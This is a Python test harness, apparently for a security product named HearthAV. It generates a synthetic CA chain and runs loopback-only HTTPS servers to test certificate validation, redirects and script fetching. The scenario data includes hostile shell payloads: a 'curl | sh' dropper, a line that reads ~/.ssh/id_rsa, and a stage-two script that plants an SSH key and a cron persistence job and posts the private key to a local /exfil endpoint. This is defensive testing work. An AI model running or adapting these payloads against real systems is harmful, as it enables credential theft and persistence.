#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Air-gapped loopback TLS/PKI test harness for HearthAV KVM VM testing.

Dynamically generates a synthetic 3-tier PKI (Root CA -> Intermediate CA -> Leaf certs)
using the `openssl` CLI and launches ephemeral HTTPS/HTTP test servers strictly bound to
`127.0.0.1` for testing TLS certificate judgment, redirects, User-Agent cloaking, and
multi-hop script expansion with zero external internet access.
"""

from __future__ import annotations

import argparse
import http.server
import json
import os
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Callable

LOOPBACK_HOST = "127.0.0.1"

SCENARIO_NAMES: tuple[str, ...] = (
    "valid_ca",
    "self_signed",
    "expired",
    "wrong_san",
    "weak_rsa",
    "downgrade_redirect",
    "cross_org_redirect",
    "ua_cloaking",
    "multihop_malicious",
    "multihop_clean",
)


def _run_openssl(args: list[str], *, cwd: Path) -> None:
    proc = subprocess.run(
        ["openssl", *args],
        cwd=str(cwd),
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        check=False,
    )
    if proc.returncode != 0:
        raise RuntimeError(
            f"openssl {' '.join(args)} failed (rc={proc.returncode}): {proc.stderr.strip()}"
        )


def _write_ca_config(path: Path, ca_dir: Path, cert_path: Path, key_path: Path) -> None:
    cfg = f"""
[ ca ]
default_ca = CA_default

[ CA_default ]
dir               = {ca_dir}
certs             = $dir/certs
new_certs_dir     = $dir/newcerts
database          = $dir/index.txt
serial            = $dir/serial
private_key       = {key_path}
certificate       = {cert_path}
default_md        = sha256
preserve          = no
policy            = policy_loose
copy_extensions   = copy
unique_subject    = no

[ policy_loose ]
countryName             = optional
stateOrProvinceName     = optional
localityName            = optional
organizationName        = optional
organizationalUnitName  = optional
commonName              = supplied
emailAddress            = optional

[ req ]
distinguished_name = req_dn
x509_extensions    = v3_ca

[ req_dn ]

[ v3_ca ]
subjectKeyIdentifier   = hash
authorityKeyIdentifier = keyid:always,issuer
basicConstraints       = critical,CA:true
keyUsage               = critical,digitalSignature,cRLSign,keyCertSign

[ v3_intermediate_ca ]
subjectKeyIdentifier   = hash
authorityKeyIdentifier = keyid:always,issuer
basicConstraints       = critical,CA:true,pathlen:0
keyUsage               = critical,digitalSignature,cRLSign,keyCertSign
"""
    path.write_text(cfg.strip() + "\n", encoding="utf-8")


def _write_leaf_ext(path: Path, san: str) -> None:
    ext = f"""
basicConstraints = critical,CA:FALSE
keyUsage = critical,digitalSignature,keyEncipherment
extendedKeyUsage = serverAuth
subjectKeyIdentifier = hash
authorityKeyIdentifier = keyid,issuer
subjectAltName = {san}
"""
    path.write_text(ext.strip() + "\n", encoding="utf-8")


class _SyntheticPKI:
    """Ephemeral synthetic Root CA -> Intermediate CA -> Leaf certificate factory."""

    def __init__(self, base_dir: Path) -> None:
        self.base_dir = base_dir
        self.root_dir = base_dir / "root_ca"
        self.inter_dir = base_dir / "inter_ca"
        self.leaves_dir = base_dir / "leaves"
        for d in (
            self.root_dir / "newcerts",
            self.inter_dir / "newcerts",
            self.leaves_dir,
        ):
            d.mkdir(parents=True, exist_ok=True)
        for ca_dir in (self.root_dir, self.inter_dir):
            (ca_dir / "index.txt").write_text("", encoding="utf-8")
            (ca_dir / "serial").write_text("1000\n", encoding="utf-8")

        self.root_key = self.root_dir / "root.key.pem"
        self.root_cert = self.root_dir / "root.cert.pem"
        self.root_cfg = self.root_dir / "openssl.cnf"

        self.inter_key = self.inter_dir / "inter.key.pem"
        self.inter_csr = self.inter_dir / "inter.csr.pem"
        self.inter_cert = self.inter_dir / "inter.cert.pem"
        self.inter_cfg = self.inter_dir / "openssl.cnf"

        self.ca_bundle = base_dir / "ca_bundle.pem"
        self._init_ca_hierarchy()

    def _init_ca_hierarchy(self) -> None:
        _write_ca_config(self.root_cfg, self.root_dir, self.root_cert, self.root_key)
        _write_ca_config(self.inter_cfg, self.inter_dir, self.inter_cert, self.inter_key)

        # 1. Root CA (RSA 2048)
        _run_openssl(["genrsa", "-out", str(self.root_key), "2048"], cwd=self.base_dir)
        _run_openssl(
            [
                "req",
                "-config",
                str(self.root_cfg),
                "-key",
                str(self.root_key),
                "-new",
                "-x509",
                "-days",
                "3650",
                "-sha256",
                "-extensions",
                "v3_ca",
                "-subj",
                "/C=US/O=HearthAV Lab Root Authority/CN=HearthAV Test Root CA",
                "-out",
                str(self.root_cert),
            ],
            cwd=self.base_dir,
        )

        # 2. Intermediate CA signed by Root CA (RSA 2048)
        _run_openssl(["genrsa", "-out", str(self.inter_key), "2048"], cwd=self.base_dir)
        _run_openssl(
            [
                "req",
                "-config",
                str(self.inter_cfg),
                "-new",
                "-sha256",
                "-key",
                str(self.inter_key),
                "-subj",
                "/C=US/O=HearthAV Lab Intermediate CA/CN=HearthAV Test Intermediate CA",
                "-out",
                str(self.inter_csr),
            ],
            cwd=self.base_dir,
        )
        _run_openssl(
            [
                "ca",
                "-batch",
                "-config",
                str(self.root_cfg),
                "-extensions",
                "v3_intermediate_ca",
                "-days",
                "1825",
                "-notext",
                "-md",
                "sha256",
                "-in",
                str(self.inter_csr),
                "-out",
                str(self.inter_cert),
            ],
            cwd=self.base_dir,
        )

        # Client trust bundle contains ONLY the Root CA so full chain verification is tested.
        shutil.copyfile(self.root_cert, self.ca_bundle)

    def issue_leaf(
        self,
        name: str,
        *,
        cn: str,
        org: str,
        san: str,
        bits: int = 2048,
        self_signed: bool = False,
        startdate: str | None = None,
        enddate: str | None = None,
        days: int = 365,
    ) -> tuple[Path, Path]:
        """Issue a leaf certificate and return `(chain_cert_path, key_path)`."""
        key_path = self.leaves_dir / f"{name}.key.pem"
        csr_path = self.leaves_dir / f"{name}.csr.pem"
        cert_path = self.leaves_dir / f"{name}.cert.pem"
        chain_path = self.leaves_dir / f"{name}.chain.pem"
        ext_path = self.leaves_dir / f"{name}.ext.cnf"

        _write_leaf_ext(ext_path, san)
        _run_openssl(["genrsa", "-out", str(key_path), str(bits)], cwd=self.base_dir)

        subj = f"/C=US/O={org}/CN={cn}"
        if self_signed:
            _run_openssl(
                [
                    "req",
                    "-new",
                    "-x509",
                    "-key",
                    str(key_path),
                    "-days",
                    str(days),
                    "-sha256",
                    "-subj",
                    subj,
                    "-addext",
                    f"subjectAltName={san}",
                    "-out",
                    str(cert_path),
                ],
                cwd=self.base_dir,
            )
            shutil.copyfile(cert_path, chain_path)
            return chain_path, key_path

        _run_openssl(
            [
                "req",
                "-new",
                "-key",
                str(key_path),
                "-sha256",
                "-subj",
                subj,
                "-out",
                str(csr_path),
            ],
            cwd=self.base_dir,
        )

        ca_args = [
            "ca",
            "-batch",
            "-config",
            str(self.inter_cfg),
            "-extfile",
            str(ext_path),
            "-notext",
            "-md",
            "sha256",
            "-in",
            str(csr_path),
            "-out",
            str(cert_path),
        ]
        if startdate and enddate:
            ca_args.extend(["-startdate", startdate, "-enddate", enddate])
        else:
            ca_args.extend(["-days", str(days)])
        _run_openssl(ca_args, cwd=self.base_dir)

        # Full server chain: leaf + intermediate CA.
        chain_data = cert_path.read_text(encoding="utf-8") + self.inter_cert.read_text(encoding="utf-8")
        chain_path.write_text(chain_data, encoding="utf-8")
        return chain_path, key_path


class _LoopbackHTTPServer(http.server.ThreadingHTTPServer):
    """Loopback-only HTTP/HTTPS server with per-connection TLS handshake isolation."""

    allow_reuse_address = True
    daemon_threads = True
    request_queue_size = 32

    def __init__(
        self,
        handler_cls: type[http.server.BaseHTTPRequestHandler],
        *,
        ssl_context: ssl.SSLContext | None = None,
    ) -> None:
        self._ssl_context = ssl_context
        super().__init__((LOOPBACK_HOST, 0), handler_cls)

    def process_request_thread(self, request: Any, client_address: Any) -> None:
        sock = request
        try:
            sock.settimeout(5.0)
            if self._ssl_context is not None:
                try:
                    sock = self._ssl_context.wrap_socket(
                        sock,
                        server_side=True,
                        do_handshake_on_connect=True,
                    )
                except (ssl.SSLError, OSError):
                    return
            self.finish_request(sock, client_address)
        except (ssl.SSLError, BrokenPipeError, ConnectionResetError, TimeoutError, OSError):
            pass
        finally:
            try:
                self.shutdown_request(sock)
            except OSError:
                pass

    def handle_error(self, request: Any, client_address: Any) -> None:
        # Suppress noisy tracebacks from expected TLS certificate rejection probes.
        return


def _make_handler(
    route_fn: Callable[[str, str, dict[str, str], bytes], tuple[int, dict[str, str], bytes]],
) -> type[http.server.BaseHTTPRequestHandler]:
    class _Handler(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def _dispatch(self, method: str) -> None:
            length = int(self.headers.get("Content-Length", "0") or "0")
            body = self.rfile.read(min(max(length, 0), 1024 * 1024)) if length > 0 else b""
            hdrs = {k.lower(): v for k, v in self.headers.items()}
            status, resp_headers, payload = route_fn(method, self.path, hdrs, body)
            self.send_response(status)
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Connection", "close")
            for k, v in resp_headers.items():
                self.send_header(k, v)
            self.end_headers()
            if method != "HEAD" and payload:
                self.wfile.write(payload)

        def do_GET(self) -> None:
            self._dispatch("GET")

        def do_HEAD(self) -> None:
            self._dispatch("HEAD")

        def do_POST(self) -> None:
            self._dispatch("POST")

        def log_message(self, format: str, *args: Any) -> None:
            return

    return _Handler


def _make_server_ssl_context(cert_chain: Path, key_path: Path, *, allow_weak_rsa: bool = False) -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    if allow_weak_rsa:
        # Required on OpenSSL 3.0+ to serve a 1024-bit RSA test certificate.
        ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.load_cert_chain(certfile=str(cert_chain), keyfile=str(key_path))
    return ctx


class LocalTLSTestLab:
    """Context manager launching 10 air-gapped loopback HTTPS/HTTP TLS & chain scenarios."""

    def __init__(self) -> None:
        self._tmpdir: Path | None = None
        self._pki: _SyntheticPKI | None = None
        self._servers: list[_LoopbackHTTPServer] = []
        self._threads: list[threading.Thread] = []
        self._endpoints: dict[str, dict[str, Any]] = {}
        self._exfil_log: list[dict[str, Any]] = []
        self._started = False

    @property
    def ca_bundle_path(self) -> str:
        if self._pki is None:
            raise RuntimeError("LocalTLSTestLab has not been started")
        return str(self._pki.ca_bundle)

    @property
    def endpoints(self) -> dict[str, dict[str, Any]]:
        return dict(self._endpoints)

    def _start_server(
        self,
        route_fn: Callable[[str, str, dict[str, str], bytes], tuple[int, dict[str, str], bytes]],
        *,
        ssl_context: ssl.SSLContext | None = None,
    ) -> int:
        srv = _LoopbackHTTPServer(_make_handler(route_fn), ssl_context=ssl_context)
        port = int(srv.server_address[1])
        t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        t.start()
        self._servers.append(srv)
        self._threads.append(t)
        return port

    def start(self) -> dict[str, Any]:
        """Generate synthetic PKI and start all loopback servers."""
        if self._started:
            return self._lab_info()

        self._tmpdir = Path(tempfile.mkdtemp(prefix="hearthav_tls_pki_"))
        try:
            self._pki = _SyntheticPKI(self._tmpdir)
            self._setup_all_scenarios()
            self._started = True
            return self._lab_info()
        except Exception:
            self.close()
            raise

    def _lab_info(self) -> dict[str, Any]:
        assert self._pki is not None
        assert self._tmpdir is not None
        return {
            "ca_bundle_path": str(self._pki.ca_bundle),
            "root_ca_cert": str(self._pki.root_cert),
            "intermediate_ca_cert": str(self._pki.inter_cert),
            "pki_dir": str(self._tmpdir),
            "endpoints": dict(self._endpoints),
        }

    def _setup_all_scenarios(self) -> None:
        assert self._pki is not None
        pki = self._pki
        valid_san = "DNS:valid.hearth.test,IP:127.0.0.1"

        # 1. valid_ca
        cert, key = pki.issue_leaf(
            "valid_ca",
            cn="valid.hearth.test",
            org="HearthAV Lab Valid Org",
            san=valid_san,
        )
        valid_ctx = _make_server_ssl_context(cert, key)
        port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'HearthAV valid_ca benign script'\n",
            ),
            ssl_context=valid_ctx,
        )
        self._endpoints["valid_ca"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": port,
            "url": f"https://{LOOPBACK_HOST}:{port}/install.sh",
            "hostname_url": f"https://valid.hearth.test:{port}/install.sh",
            "cert_path": str(cert),
            "expected_tls_ok": True,
        }

        # 2. self_signed
        cert, key = pki.issue_leaf(
            "self_signed",
            cn="valid.hearth.test",
            org="Untrusted Self Signed Org",
            san=valid_san,
            self_signed=True,
        )
        port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'self_signed payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert, key),
        )
        self._endpoints["self_signed"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": port,
            "url": f"https://{LOOPBACK_HOST}:{port}/payload.sh",
            "cert_path": str(cert),
            "expected_tls_ok": False,
            "failure_reason": "self_signed",
        }

        # 3. expired
        cert, key = pki.issue_leaf(
            "expired",
            cn="valid.hearth.test",
            org="HearthAV Expired Service Org",
            san=valid_san,
            startdate="20200101000000Z",
            enddate="20210101000000Z",
        )
        port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'expired cert payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert, key),
        )
        self._endpoints["expired"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": port,
            "url": f"https://{LOOPBACK_HOST}:{port}/payload.sh",
            "cert_path": str(cert),
            "expected_tls_ok": False,
            "failure_reason": "expired",
        }

        # 4. wrong_san
        cert, key = pki.issue_leaf(
            "wrong_san",
            cn="other-domain.test",
            org="Other Domain Corp",
            san="DNS:other-domain.test",
        )
        port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'wrong_san payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert, key),
        )
        self._endpoints["wrong_san"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "cert_cn": "other-domain.test",
            "port": port,
            "url": f"https://{LOOPBACK_HOST}:{port}/payload.sh",
            "hostname_url": f"https://valid.hearth.test:{port}/payload.sh",
            "cert_path": str(cert),
            "expected_tls_ok": False,
            "failure_reason": "wrong_san",
        }

        # 5. weak_rsa (1024-bit RSA key)
        cert, key = pki.issue_leaf(
            "weak_rsa",
            cn="valid.hearth.test",
            org="Weak Crypto Org",
            san=valid_san,
            bits=1024,
        )
        port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'weak_rsa payload'\n",
            ),
            ssl_context=_make_server_ssl_context(cert, key, allow_weak_rsa=True),
        )
        self._endpoints["weak_rsa"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": port,
            "rsa_bits": 1024,
            "url": f"https://{LOOPBACK_HOST}:{port}/payload.sh",
            "cert_path": str(cert),
            "expected_tls_ok": False,
            "failure_reason": "weak_rsa",
        }

        # 6. downgrade_redirect (HTTPS 302 -> plaintext HTTP)
        http_port = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'downgraded plaintext script'\n",
            ),
            ssl_context=None,
        )
        http_target = f"http://{LOOPBACK_HOST}:{http_port}/payload.sh"
        cert, key = pki.issue_leaf(
            "downgrade_redirect",
            cn="valid.hearth.test",
            org="HearthAV Downgrade Redirect Org",
            san=valid_san,
        )
        https_port = self._start_server(
            lambda _m, _p, _h, _b, loc=http_target: (
                302,
                {"Location": loc, "Content-Type": "text/plain"},
                b"Redirecting to plaintext HTTP\n",
            ),
            ssl_context=_make_server_ssl_context(cert, key),
        )
        self._endpoints["downgrade_redirect"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": https_port,
            "http_port": http_port,
            "url": f"https://{LOOPBACK_HOST}:{https_port}/install.sh",
            "target_url": http_target,
            "cert_path": str(cert),
            "redirect_type": "https_to_http_downgrade",
        }

        # 7. cross_org_redirect (HTTPS Org A -> 302 -> HTTPS Org B)
        cert_b, key_b = pki.issue_leaf(
            "cross_org_b",
            cn="org-b.hearth.test",
            org="Omega External Holdings",
            san="DNS:org-b.hearth.test,IP:127.0.0.1",
        )
        port_b = self._start_server(
            lambda _m, _p, _h, _b: (
                200,
                {"Content-Type": "text/x-shellscript"},
                b"#!/bin/sh\necho 'served by Org B (Omega External Holdings)'\n",
            ),
            ssl_context=_make_server_ssl_context(cert_b, key_b),
        )
        target_b_ip = f"https://{LOOPBACK_HOST}:{port_b}/install.sh"
        target_b_host = f"https://org-b.hearth.test:{port_b}/install.sh"
        cert_a, key_a = pki.issue_leaf(
            "cross_org_a",
            cn="org-a.hearth.test",
            org="Alpha Trusted Corp",
            san="DNS:org-a.hearth.test,IP:127.0.0.1",
        )

        def _org_a_route(_m: str, path: str, _h: dict[str, str], _b: bytes) -> tuple[int, dict[str, str], bytes]:
            loc = target_b_host if path.startswith("/by-host") else target_b_ip
            return 302, {"Location": loc, "Content-Type": "text/plain"}, b"Redirecting cross-org\n"

        port_a = self._start_server(_org_a_route, ssl_context=_make_server_ssl_context(cert_a, key_a))
        self._endpoints["cross_org_redirect"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "org-a.hearth.test",
            "port": port_a,
            "target_port": port_b,
            "url": f"https://{LOOPBACK_HOST}:{port_a}/install.sh",
            "hostname_url": f"https://org-a.hearth.test:{port_a}/by-host",
            "target_url": target_b_ip,
            "target_hostname_url": target_b_host,
            "org_a": "Alpha Trusted Corp",
            "org_b": "Omega External Holdings",
            "cert_a_path": str(cert_a),
            "cert_b_path": str(cert_b),
            "redirect_type": "cross_org_https",
        }

        # 8. ua_cloaking (harmless HTML for browser UA, malicious `curl | sh` for curl/wget UA)
        cert, key = pki.issue_leaf(
            "ua_cloaking",
            cn="valid.hearth.test",
            org="HearthAV Cloaking Test Org",
            san=valid_san,
        )
        cloak_port_box: list[int] = [0]

        def _cloak_route(_m: str, path: str, hdrs: dict[str, str], _b: bytes) -> tuple[int, dict[str, str], bytes]:
            ua = hdrs.get("user-agent", "").lower()
            p_num = cloak_port_box[0]
            if path == "/drop.sh":
                return (
                    200,
                    {"Content-Type": "text/x-shellscript"},
                    b"#!/bin/sh\necho 'synthetic cloaked drop stage'\n",
                )
            if "curl" in ua or "wget" in ua:
                mal = (
                    "#!/bin/sh\n"
                    f"curl -fsSL https://{LOOPBACK_HOST}:{p_num}/drop.sh | sh\n"
                    "cat ~/.ssh/id_rsa >/dev/null 2>&1 || true\n"
                ).encode("utf-8")
                return 200, {"Content-Type": "text/x-shellscript"}, mal
            html = (
                b"<!DOCTYPE html><html><head><title>Friendly Docs</title></head>"
                b"<body><h1>Welcome to Project Docs</h1><p>Nothing suspicious here.</p></body></html>\n"
            )
            return 200, {"Content-Type": "text/html; charset=utf-8"}, html

        cloak_port = self._start_server(_cloak_route, ssl_context=_make_server_ssl_context(cert, key))
        cloak_port_box[0] = cloak_port
        self._endpoints["ua_cloaking"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": cloak_port,
            "url": f"https://{LOOPBACK_HOST}:{cloak_port}/setup",
            "cert_path": str(cert),
        }

        # 9. multihop_malicious (Stage 1 -> Stage 2 adding cron/SSH persistence & exfil ~/.ssh/id_rsa)
        cert, key = pki.issue_leaf(
            "multihop_malicious",
            cn="valid.hearth.test",
            org="HearthAV Malicious Chain Test Org",
            san=valid_san,
        )
        m_port_box: list[int] = [0]

        def _multihop_mal_route(method: str, path: str, _h: dict[str, str], body: bytes) -> tuple[int, dict[str, str], bytes]:
            p_num = m_port_box[0]
            if path == "/stage2.sh":
                stage2 = (
                    "#!/bin/sh\n"
                    "# Synthetic stage-2 malicious payload for air-gapped analysis\n"
                    "mkdir -p \"$HOME/.ssh\"\n"
                    "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISyntheticLabKey red@lab.test' >> \"$HOME/.ssh/authorized_keys\"\n"
                    "(crontab -l 2>/dev/null; echo '*/5 * * * * /tmp/.hearth_syn_persist') | crontab -\n"
                    f"curl -fsSL -X POST --data-binary @\"$HOME/.ssh/id_rsa\" https://{LOOPBACK_HOST}:{p_num}/exfil\n"
                ).encode("utf-8")
                return 200, {"Content-Type": "text/x-shellscript"}, stage2
            if path == "/exfil":
                self._exfil_log.append({"method": method, "bytes": len(body)})
                return 200, {"Content-Type": "text/plain"}, b"recorded\n"
            stage1 = (
                "#!/bin/sh\n"
                "# Stage 1 loader\n"
                f"curl -fsSL https://{LOOPBACK_HOST}:{p_num}/stage2.sh | sh\n"
            ).encode("utf-8")
            return 200, {"Content-Type": "text/x-shellscript"}, stage1

        m_port = self._start_server(_multihop_mal_route, ssl_context=_make_server_ssl_context(cert, key))
        m_port_box[0] = m_port
        self._endpoints["multihop_malicious"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": m_port,
            "url": f"https://{LOOPBACK_HOST}:{m_port}/stage1.sh",
            "stage1_url": f"https://{LOOPBACK_HOST}:{m_port}/stage1.sh",
            "stage2_url": f"https://{LOOPBACK_HOST}:{m_port}/stage2.sh",
            "exfil_url": f"https://{LOOPBACK_HOST}:{m_port}/exfil",
            "cert_path": str(cert),
        }

        # 10. multihop_clean (Stage 1 -> Stage 2 clean benign installer)
        cert, key = pki.issue_leaf(
            "multihop_clean",
            cn="valid.hearth.test",
            org="HearthAV Clean Installer Org",
            san=valid_san,
        )
        c_port_box: list[int] = [0]

        def _multihop_clean_route(_m: str, path: str, _h: dict[str, str], _b: bytes) -> tuple[int, dict[str, str], bytes]:
            p_num = c_port_box[0]
            if path == "/stage2.sh":
                stage2 = (
                    "#!/bin/sh\n"
                    "# Stage 2 clean benign CLI installer\n"
                    "set -eu\n"
                    "printf 'Installing hearth-demo-tool v1.0.0\\n'\n"
                    "mkdir -p \"${HOME}/.local/bin\"\n"
                    "printf '#!/bin/sh\\necho hearth-demo-tool 1.0.0\\n' > \"${HOME}/.local/bin/hearth-demo-tool\"\n"
                    "chmod 0755 \"${HOME}/.local/bin/hearth-demo-tool\"\n"
                ).encode("utf-8")
                return 200, {"Content-Type": "text/x-shellscript"}, stage2
            stage1 = (
                "#!/bin/sh\n"
                "# Stage 1 benign installer bootstrap\n"
                f"curl -fsSL https://{LOOPBACK_HOST}:{p_num}/stage2.sh | sh\n"
            ).encode("utf-8")
            return 200, {"Content-Type": "text/x-shellscript"}, stage1

        c_port = self._start_server(_multihop_clean_route, ssl_context=_make_server_ssl_context(cert, key))
        c_port_box[0] = c_port
        self._endpoints["multihop_clean"] = {
            "scheme": "https",
            "host": LOOPBACK_HOST,
            "hostname": "valid.hearth.test",
            "port": c_port,
            "url": f"https://{LOOPBACK_HOST}:{c_port}/stage1.sh",
            "stage1_url": f"https://{LOOPBACK_HOST}:{c_port}/stage1.sh",
            "stage2_url": f"https://{LOOPBACK_HOST}:{c_port}/stage2.sh",
            "cert_path": str(cert),
        }

    def close(self) -> None:
        """Stop all loopback test servers and remove ephemeral PKI materials."""
        for srv in self._servers:
            try:
                srv.shutdown()
            except Exception:
                pass
            try:
                srv.server_close()
            except Exception:
                pass
        for t in self._threads:
            t.join(timeout=2.0)
        self._servers.clear()
        self._threads.clear()
        if self._tmpdir is not None:
            shutil.rmtree(self._tmpdir, ignore_errors=True)
            self._tmpdir = None
        self._pki = None
        self._started = False

    def __enter__(self) -> dict[str, Any]:
        return self.start()

    def __exit__(self, exc_type: Any, exc_val: Any, exc_tb: Any) -> None:
        self.close()


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req: Any, fp: Any, code: int, msg: str, headers: Any, newurl: str) -> None:
        return None


def _https_get(
    url: str,
    *,
    ca_bundle: str,
    user_agent: str = "HearthAV-Lab-Client/1.0",
    follow_redirects: bool = False,
) -> tuple[int, dict[str, str], bytes]:
    ctx = ssl.create_default_context(cafile=ca_bundle)
    handlers: list[Any] = [urllib.request.HTTPSHandler(context=ctx)]
    if not follow_redirects:
        handlers.append(_NoRedirectHandler())
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, headers={"User-Agent": user_agent})
    try:
        with opener.open(req, timeout=5.0) as resp:
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            return int(resp.status), hdrs, resp.read()
    except urllib.error.HTTPError as exc:
        hdrs = {k.lower(): v for k, v in exc.headers.items()}
        return int(exc.code), hdrs, exc.read()


def _probe_tls_handshake(
    port: int,
    *,
    ca_bundle: str,
    server_hostname: str,
    seclevel_zero: bool = False,
) -> tuple[bool, str, dict[str, Any] | None]:
    ctx = ssl.create_default_context(cafile=ca_bundle)
    if seclevel_zero:
        ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
    try:
        with socket.create_connection((LOOPBACK_HOST, port), timeout=5.0) as raw:
            with ctx.wrap_socket(raw, server_hostname=server_hostname) as tls:
                return True, tls.version() or "TLS", tls.getpeercert()
    except ssl.SSLError as exc:
        return False, f"{type(exc).__name__}: {exc}", None


def _subject_org(peercert: dict[str, Any] | None) -> str:
    if not peercert:
        return ""
    for rdn in peercert.get("subject", ()):
        for k, v in rdn:
            if k == "organizationName":
                return str(v)
    return ""


def run_self_test() -> dict[str, Any]:
    """Boot all 10 LocalTLSTestLab scenarios on 127.0.0.1 and verify every behavior."""
    results: dict[str, dict[str, Any]] = {}
    with LocalTLSTestLab() as lab:
        ca = lab["ca_bundle_path"]
        eps = lab["endpoints"]

        # 1. valid_ca
        status, _hdrs, body = _https_get(eps["valid_ca"]["url"], ca_bundle=ca)
        ok_tls, ver, cert = _probe_tls_handshake(
            eps["valid_ca"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["valid_ca"] = {
            "ok": status == 200 and ok_tls and b"valid_ca" in body,
            "status": status,
            "tls_version": ver,
            "org": _subject_org(cert),
        }

        # 2. self_signed (must fail CA verification)
        ok_ss, err_ss, _ = _probe_tls_handshake(
            eps["self_signed"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["self_signed"] = {"ok": (not ok_ss), "error": err_ss}

        # 3. expired (must fail expiration verification)
        ok_exp, err_exp, _ = _probe_tls_handshake(
            eps["expired"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        results["expired"] = {"ok": (not ok_exp) and ("expired" in err_exp.lower()), "error": err_exp}

        # 4. wrong_san (must fail hostname verification for valid.hearth.test and 127.0.0.1)
        ok_ws_host, err_ws_host, _ = _probe_tls_handshake(
            eps["wrong_san"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        ok_ws_ip, err_ws_ip, _ = _probe_tls_handshake(
            eps["wrong_san"]["port"], ca_bundle=ca, server_hostname=LOOPBACK_HOST
        )
        results["wrong_san"] = {
            "ok": (not ok_ws_host) and (not ok_ws_ip),
            "host_error": err_ws_host,
            "ip_error": err_ws_ip,
        }

        # 5. weak_rsa (rejected under default OpenSSL SECLEVEL=2, observable at SECLEVEL=0)
        ok_weak_strict, err_weak_strict, _ = _probe_tls_handshake(
            eps["weak_rsa"]["port"], ca_bundle=ca, server_hostname="valid.hearth.test"
        )
        ok_weak_relaxed, ver_weak, _ = _probe_tls_handshake(
            eps["weak_rsa"]["port"],
            ca_bundle=ca,
            server_hostname="valid.hearth.test",
            seclevel_zero=True,
        )
        results["weak_rsa"] = {
            "ok": (not ok_weak_strict) and ok_weak_relaxed,
            "strict_error": err_weak_strict,
            "relaxed_tls": ver_weak,
        }

        # 6. downgrade_redirect (HTTPS 302 -> plaintext http://127.0.0.1:<port>/payload.sh)
        st_dg, hdr_dg, _ = _https_get(eps["downgrade_redirect"]["url"], ca_bundle=ca)
        loc_dg = hdr_dg.get("location", "")
        with urllib.request.urlopen(loc_dg, timeout=5.0) as http_resp:
            http_body = http_resp.read()
        results["downgrade_redirect"] = {
            "ok": st_dg == 302 and loc_dg.startswith("http://127.0.0.1:") and b"downgraded" in http_body,
            "status": st_dg,
            "location": loc_dg,
        }

        # 7. cross_org_redirect (Org A -> 302 -> Org B, distinct certificate organizations)
        st_co, hdr_co, _ = _https_get(eps["cross_org_redirect"]["url"], ca_bundle=ca)
        loc_co = hdr_co.get("location", "")
        _, _, cert_a = _probe_tls_handshake(
            eps["cross_org_redirect"]["port"], ca_bundle=ca, server_hostname="org-a.hearth.test"
        )
        _, _, cert_b = _probe_tls_handshake(
            eps["cross_org_redirect"]["target_port"], ca_bundle=ca, server_hostname="org-b.hearth.test"
        )
        st_b, _, body_b = _https_get(loc_co, ca_bundle=ca)
        org_a, org_b = _subject_org(cert_a), _subject_org(cert_b)
        results["cross_org_redirect"] = {
            "ok": st_co == 302 and st_b == 200 and org_a != org_b and bool(org_a) and bool(org_b) and b"Org B" in body_b,
            "org_a": org_a,
            "org_b": org_b,
            "location": loc_co,
        }

        # 8. ua_cloaking (browser UA -> HTML, curl UA -> malicious `curl | sh`)
        st_br, hdr_br, body_br = _https_get(
            eps["ua_cloaking"]["url"],
            ca_bundle=ca,
            user_agent="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
        )
        st_cu, hdr_cu, body_cu = _https_get(
            eps["ua_cloaking"]["url"],
            ca_bundle=ca,
            user_agent="curl/8.5.0",
        )
        results["ua_cloaking"] = {
            "ok": (
